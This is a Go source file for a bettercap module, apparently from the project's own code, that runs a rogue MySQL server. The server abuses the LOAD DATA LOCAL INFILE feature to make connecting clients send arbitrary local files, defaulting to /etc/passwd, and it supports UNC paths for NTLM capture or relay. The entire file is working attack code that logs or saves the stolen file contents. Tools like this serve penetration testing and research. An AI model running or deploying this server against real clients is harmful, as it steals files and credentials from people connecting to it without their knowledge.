package mysql_server

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"strings"

	"github.com/bettercap/bettercap/v2/packets"
	"github.com/bettercap/bettercap/v2/session"

	"github.com/evilsocket/islazy/tui"
)

type MySQLServer struct {
	session.SessionModule
	address  *net.TCPAddr
	listener *net.TCPListener
	infile   string
	outfile  string
}

func NewMySQLServer(s *session.Session) *MySQLServer {
	mod := &MySQLServer{
		SessionModule: session.NewSessionModule("mysql.server", s),
	}

	mod.AddParam(session.NewStringParameter("mysql.server.infile",
		"/etc/passwd",
		"",
		"File you want to read. UNC paths are also supported."))

	mod.AddParam(session.NewStringParameter("mysql.server.outfile",
		"",
		"",
		"If filled, the INFILE buffer will be saved to this path instead of being logged."))

	mod.AddParam(session.NewStringParameter("mysql.server.address",
		session.ParamIfaceAddress,
		session.IPv4Validator,
		"Address to bind the mysql server to."))

	mod.AddParam(session.NewIntParameter("mysql.server.port",
		"3306",
		"Port to bind the mysql server to."))

	mod.AddHandler(session.NewModuleHandler("mysql.server on", "",
		"Start mysql server.",
		func(args []string) error {
			return mod.Start()
		}))

	mod.AddHandler(session.NewModuleHandler("mysql.server off", "",
		"Stop mysql server.",
		func(args []string) error {
			return mod.Stop()
		}))

	return mod
}

func (mod *MySQLServer) Name() string {
	return "mysql.server"
}

func (mod *MySQLServer) Description() string {
	return "A simple Rogue MySQL server, to be used to exploit LOCAL INFILE and read arbitrary files from the client."
}

func (mod *MySQLServer) Author() string {
	return "Bernardo Rodrigues (https://twitter.com/bernardomr)"
}

func (mod *MySQLServer) Configure() error {
	var err error
	var address string
	var port int

	if mod.Running() {
		return session.ErrAlreadyStarted(mod.Name())
	} else if err, mod.infile = mod.StringParam("mysql.server.infile"); err != nil {
		return err
	} else if err, mod.outfile = mod.StringParam("mysql.server.outfile"); err != nil {
		return err
	} else if err, address = mod.StringParam("mysql.server.address"); err != nil {
		return err
	} else if err, port = mod.IntParam("mysql.server.port"); err != nil {
		return err
	} else if mod.address, err = net.ResolveTCPAddr("tcp", fmt.Sprintf("%s:%d", address, port)); err != nil {
		return err
	} else if mod.listener, err = net.ListenTCP("tcp", mod.address); err != nil {
		return err
	}
	return nil
}

func (mod *MySQLServer) Start() error {
	if err := mod.Configure(); err != nil {
		return err
	}

	return mod.SetRunning(true, func() {
		mod.Info("server starting on address %s", mod.address)
		for mod.Running() {
			conn, err := mod.listener.AcceptTCP()
			if err != nil {
				if mod.Running() {
					mod.Warning("error while accepting tcp connection: %s", err)
				}
				continue
			}
			if err := mod.handleConnection(conn); err != nil {
				mod.Warning("%s", err)
			}
		}
	})
}

func (mod *MySQLServer) handleConnection(conn net.Conn) error {
	defer conn.Close()

	clientAddress := strings.Split(conn.RemoteAddr().String(), ":")[0]
	mod.Info("connection from %s", clientAddress)

	if err := writeAll(conn, packets.MySQLGreeting); err != nil {
		return fmt.Errorf("error while writing server greeting: %s", err)
	}

	reader := bufio.NewReader(conn)
	handshake, _, err := readMySQLPacket(reader)
	if err != nil {
		return fmt.Errorf("error while reading client message: %s", err)
	}
	username, loadData, err := parseClientHandshake(handshake)
	if err != nil {
		return err
	}

	mod.Info("can use LOAD DATA LOCAL: %t", loadData)
	mod.Info("login request username: %s", tui.Bold(username))

	if err := writeAll(conn, packets.MySQLFirstResponseOK); err != nil {
		return fmt.Errorf("error while writing server first response ok: %s", err)
	}
	// Consume the client's authentication completion / first query packet
	// before answering it with our LOCAL INFILE request.
	if _, _, err := readMySQLPacket(reader); err != nil {
		return fmt.Errorf("error while reading client message: %s", err)
	}
	if err := writeAll(conn, packets.MySQLGetFile(mod.infile)); err != nil {
		return fmt.Errorf("error while writing server get file request: %s", err)
	}

	fileData, lastSeq, refused, clientErr, err := readLocalInfileResponse(reader)
	if err != nil {
		return fmt.Errorf("error while reading client response: %s", err)
	}

	if strings.HasPrefix(mod.infile, "\\") {
		mod.Info("NTLM from '%s' relayed to %s", clientAddress, mod.infile)
	} else if refused {
		if clientErr != "" {
			return fmt.Errorf("client refused LOCAL INFILE request for %s: %s", mod.infile, strings.TrimSpace(clientErr))
		}
		return fmt.Errorf("client sent no data for %s (LOCAL INFILE is disabled on the client, use --local-infile=1, or the file is empty/unreadable)", mod.infile)
	} else {
		mod.Info("read file ( %s ) is %d bytes", mod.infile, len(fileData))
		if mod.outfile == "" {
			mod.Info("\n%s", string(fileData))
		} else {
			mod.Info("saving to %s ...", mod.outfile)
			if err := os.WriteFile(mod.outfile, fileData, 0755); err != nil {
				return fmt.Errorf("error while saving the file: %s", err)
			}
		}
	}

	if err := writeAll(conn, mysqlOKPacket(lastSeq+1)); err != nil {
		return fmt.Errorf("error while writing server second response ok: %s", err)
	}
	return nil
}

func (mod *MySQLServer) Stop() error {
	return mod.SetRunning(false, func() {
		defer mod.listener.Close()
	})
}
